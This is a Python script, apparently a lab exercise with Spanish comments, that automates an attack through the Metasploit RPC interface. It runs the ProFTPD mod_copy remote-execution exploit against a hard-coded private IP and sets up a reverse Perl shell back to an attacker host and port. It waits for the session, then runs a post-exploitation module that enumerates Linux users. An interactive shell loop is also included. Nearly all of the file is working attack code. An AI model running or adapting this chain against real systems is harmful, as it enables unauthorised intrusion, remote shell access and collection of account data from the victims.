from pymetasploit3.msfrpc import MsfRpcClient
import time

def connect_metasploit():
    client = MsfRpcClient("password", ssl=True)
    print("Conectado a Metasploit")
    return client

def search_exploit(client, keyword):
    exploits = client.modules.exploits
    filtered_exploits = [exploit for exploit in exploits if keyword.lower() in exploit.lower()]
    print(f"Exploits que contienen: {keyword}")
    for exploit in filtered_exploits:
        print("-\t" + exploit)

def setup_and_run_exploit(client):
    exploit = client.modules.use("exploit", "unix/ftp/proftpd_modcopy_exec")

    # Configurar las opciones del exploit
    exploit['RHOSTS'] = '192.168.211.138'
    exploit['SITEPATH'] = '/var/www/html'

    # Configurar el payload del exploit
    payload = client.modules.use("payload", "cmd/unix/reverse_perl")
    payload['LHOST'] = '192.168.211.128'
    payload['LPORT'] = 4445

    # Ejecutar el exploit
    print("Ejecutando el exploit...")
    output = exploit.execute(payload=payload)
    print(output)
    return output['uuid']

def get_session_id(client, uuid, timeout=15):
    end_time = time.time() + timeout
    while time.time() < end_time:
        sessions = client.sessions.list
        for s in sessions:
            if sessions[s]['exploit_uuid'] == uuid:
                print(f"Se ha obtenido la sesión: {s}")
                return s
        time.sleep(1)
    print(f"No se pudo obtener la sesión asocociada con el uuid: {uuid}")
    return None

def interact_with_session(client, session_id):
    shell = client.sessions.session(session_id)
    print("Interactuando con la sesión...")
    try:
        while True:
            command = input("$ ")
            if command.lower() == "exit":
                break
            shell.write(command + "\n")
            time.sleep(1)
            print(shell.read())
    except KeyboardInterrupt:
        print("Saliendo de la sesión interactiva")

def post_exploitation(client, session_id):
    console_id = client.consoles.console().cid

    # Configurar y ejecutar el módulo de post-explotación que queremos utilizar
    exploit_module = 'post/linux/gather/enum_users'
    client.consoles.console(console_id).write(f'use {exploit_module}\n')
    client.consoles.console(console_id).write(f'set SESSION {session_id}\n')
    client.consoles.console(console_id).write(f'run\n')

    print("Esperando a que se ejecute el programa...")
    time.sleep(60) # Esperar hasta que termine de ejecutarse el módulo

    # Recuperar y mostrar los resultados
    output = client.consoles.console(console_id).read()
    print("Resultados del módulo:")
    print(output['data'])

    # Limpiar y cerrar la consola
    client.consoles.console(console_id).destroy()

def main():
    client = connect_metasploit()
    uuid = setup_and_run_exploit(client)
    session_id = get_session_id(client, uuid)

    if session_id:
        post_exploitation(client, int(session_id))
        #  interact_with_session(client, session_id)
    # keyword = input("Introduce la palabra clave por la que buscar entre los exploits: ")
    # search_exploit(client, keyword)

if __name__ == '__main__':
    main()